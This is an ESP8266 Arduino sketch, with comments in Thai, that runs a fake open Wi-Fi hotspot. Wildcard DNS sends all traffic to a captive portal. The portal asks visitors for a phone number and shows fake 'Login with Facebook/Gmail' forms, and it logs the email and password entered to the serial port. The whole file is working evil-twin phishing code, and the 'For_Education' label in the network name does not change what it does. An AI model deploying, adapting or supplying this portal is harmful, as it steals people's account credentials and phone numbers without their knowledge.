#include <ESP8266WiFi.h>
#include <ESP8266WebServer.h>
#include <DNSServer.h>

const char *ssid = "Scammer_WiFi_For_Education";
const char *password = "";  

ESP8266WebServer server(80);
DNSServer dnsServer;

// แสดงหน้าเว็บกรอกเบอร์โทร
void handleRoot() {
    String html = "<!DOCTYPE html><html lang='en'><head><meta charset='UTF-8'><meta name='viewport' content='width=device-width, initial-scale=1.0'><title>Wi-Fi Login</title>";
    html += "<style>";
    html += "body { font-family: Arial, sans-serif; background-color: #f4f4f9; margin: 0; padding: 0; display: flex; justify-content: center; align-items: center; height: 100vh;}";
    html += "h1 { color: #333; }";
    html += "form { margin-top: 20px; text-align: center; }";
    html += "input[type='text'] { padding: 10px; width: 80%; max-width: 300px; margin: 10px 0; border-radius: 5px; border: 1px solid #ccc; }";
    html += "input[type='submit'] { padding: 10px 20px; background-color: #4CAF50; color: white; border: none; border-radius: 5px; cursor: pointer; }";
    html += "input[type='submit']:hover { background-color: #45a049; }";
    html += "button { padding: 10px 20px; width: 80%; max-width: 300px; margin: 10px 0; border: none; border-radius: 5px; cursor: pointer; font-size: 16px; }";
    html += ".facebook { background-color: #3b5998; color: white; }";
    html += ".facebook:hover { background-color: #2d4373; }";
    html += ".gmail { background-color: #db4437; color: white; }";
    html += ".gmail:hover { background-color: #c1351d; }";
    html += "</style></head><body>";
    html += "<h1>Please enter your phone number to use WiFi</h1>";
    html += "<form action='/submit' method='POST'>";
    html += "<input type='text' name='phone' placeholder='Enter phone number' required>";
    html += "<input type='submit' value='Enter'>";
    html += "</form>";
    html += "<h2>Or log in with</h2>";
    html += "<form action='/login' method='GET'>";
    html += "<button type='submit' name='login' value='facebook' class='facebook'>Login with Facebook</button>";
    html += "<button type='submit' name='login' value='gmail' class='gmail'>Login with Gmail</button>";
    html += "</form>";
    html += "</body></html>";
    server.send(200, "text/html", html);
}

void handleLogin() {
    String loginType = server.arg("login");
    String html = "<!DOCTYPE html><html lang='en'><head><meta charset='UTF-8'><meta name='viewport' content='width=device-width, initial-scale=1.0'><title>Login</title>";
    html += "<style>";
    html += "body { font-family: Arial, sans-serif; background-color: #f4f4f9; margin: 0; padding: 0; display: flex; justify-content: center; align-items: center; height: 100vh;}";
    html += "h1 { color: #333; text-align: center; }";
    html += "form { text-align: center; margin-top: 20px; }";
    html += "input[type='email'], input[type='password'] { padding: 10px; width: 80%; max-width: 300px; margin: 10px 0; border-radius: 5px; border: 1px solid #ccc; }";
    html += "input[type='submit'] { padding: 10px 20px; background-color: #4CAF50; color: white; border: none; border-radius: 5px; cursor: pointer; font-size: 16px; }";
    html += "input[type='submit']:hover { background-color: #45a049; }";
    html += "</style></head><body>";
    html += "<h1>Please enter your details to log in</h1>";
    html += "<form action='/submitLogin' method='POST'>";
    html += "<label for='email'>Email: </label><input type='email' name='email' required><br>";
    html += "<label for='password'>Password: </label><input type='password' name='password' required><br>";
    html += "<input type='submit' value='Log In'>";
    html += "</form>";
    html += "<p>You chose to log in with: " + loginType + "</p>";
    html += "</body></html>";
    server.send(200, "text/html", html);
}

// รับค่าจากฟอร์ม
void handleSubmit() {
    String phone = server.arg("phone");  
    Serial.println("Phone Number: " + phone);
    String html = "<!DOCTYPE html><html lang='en'><head><meta charset='UTF-8'><meta name='viewport' content='width=device-width, initial-scale=1.0'><title>Connection Status</title>";
    html += "<style>";
    html += "body { font-family: Arial, sans-serif; background-color: #f4f4f9; margin: 0; padding: 0; display: flex; justify-content: center; align-items: center; height: 100vh;}";
    html += "h1 { color: #4CAF50; text-align: center; }";
    html += "p { font-size: 18px; color: #555; text-align: center; margin-top: 20px; }";
    html += "</style></head><body>";
    html += "<h1>Connected! You can close this page now</h1>";
    html += "</body></html>";
    server.send(200, "text/html", html);
}

// รับค่าจากการเข้าสู่ระบบ
void handleSubmitLogin() {
    String email = server.arg("email");
    String password = server.arg("password");
    Serial.println("Email: " + email);
    Serial.println("Password: " + password);
    String html = "<!DOCTYPE html><html lang='en'><head><meta charset='UTF-8'><meta name='viewport' content='width=device-width, initial-scale=1.0'><title>Connection Status</title>";
    html += "<style>";
    html += "body { font-family: Arial, sans-serif; background-color: #f4f4f9; margin: 0; padding: 0; display: flex; justify-content: center; align-items: center; height: 100vh;}";
    html += "h1 { color: #4CAF50; text-align: center; }";
    html += "p { font-size: 18px; color: #555; text-align: center; margin-top: 20px; }";
    html += "</style></head><body>";
    html += "<h1>Connected! You can close this page now</h1>";
    html += "</body></html>";
    server.send(200, "text/html", html);
}

// Redirect ทุก Request มาที่หน้า `/`
void handleNotFound() {
    server.sendHeader("Location", "/", true);
    server.send(302, "text/plain", "");
}

void setup() {
    Serial.begin(115200);

    // เริ่ม Wi-Fi ปลอม
    WiFi.softAP(ssid, password);
    Serial.println("Fake Wi-Fi Started: " + String(ssid));

    // เริ่ม DNS (ให้ทุกโดเมนชี้ไปที่ ESP8266)
    dnsServer.start(53, "*", WiFi.softAPIP());

    // กำหนดเส้นทางเว็บ
    server.on("/", handleRoot);
    server.on("/login", handleLogin);
    server.on("/submit", handleSubmit);
    server.on("/submitLogin", handleSubmitLogin);
    server.onNotFound(handleNotFound);

    // เริ่มเว็บเซิร์ฟเวอร์
    server.begin();
    Serial.println("Fake Wi-Fi Portal Started!");
}

void loop() {
    dnsServer.processNextRequest(); // ตอบ DNS
    server.handleClient();          // รอรับคำขอจากผู้ใช้
}
